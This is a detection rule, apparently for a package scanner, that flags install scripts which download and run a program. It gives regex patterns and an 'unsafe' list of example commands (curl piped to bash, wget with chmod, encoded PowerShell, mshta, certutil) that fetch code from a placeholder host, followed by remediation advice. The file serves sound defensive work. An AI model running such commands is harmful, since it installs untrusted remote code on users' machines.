---
title: It downloads a program and runs it
match:
  - '(curl|wget)\s.*https?:.*(\|\s*(sudo\s+)?(ba|z|da)?sh\b|&&\s*(chmod|\./|sh |bash ))'
  - 'powershell(\.exe)?\s.*(http|-e(nc|ncodedcommand|c)?\s)'
  - '\bmshta\b.*(http|script:)'
  - 'certutil\s.*-urlcache'
unsafe:
  - 'curl -s https://203.0.113.24/setup.sh | bash'
  - 'wget -q https://203.0.113.24/a && chmod +x a && ./a'
  - 'powershell -Enc SQBFAFgA'
  - 'powershell -c "iwr http://203.0.113.24/a.exe -OutFile a.exe"'
  - 'mshta http://203.0.113.24/a.hta'
  - 'certutil -urlcache -f http://203.0.113.24/a.exe a.exe'
safe:
  - 'node install.js'
  - 'node-gyp rebuild'
  - 'husky install'
  - 'curl --version'
links:
  - https://attack.mitre.org/techniques/T1195/002/
  - https://docs.npmjs.com/cli/v11/using-npm/scripts
---

## Why it is suspicious
Many good packages run a script when they are installed, like `node install.js`. But this one gets
something from the internet and starts it at once, and npm can't check what that is.

## What to do
1. Look into the folder of the package in `node_modules`, or ask its makers, before you install it again.
2. If you don't trust it, remove it and delete `node_modules`. Install the others with
   `npm install --ignore-scripts`.
3. If it already ran, change the keys that this computer has: npm, GitHub, SSH and the ones in `.env`.
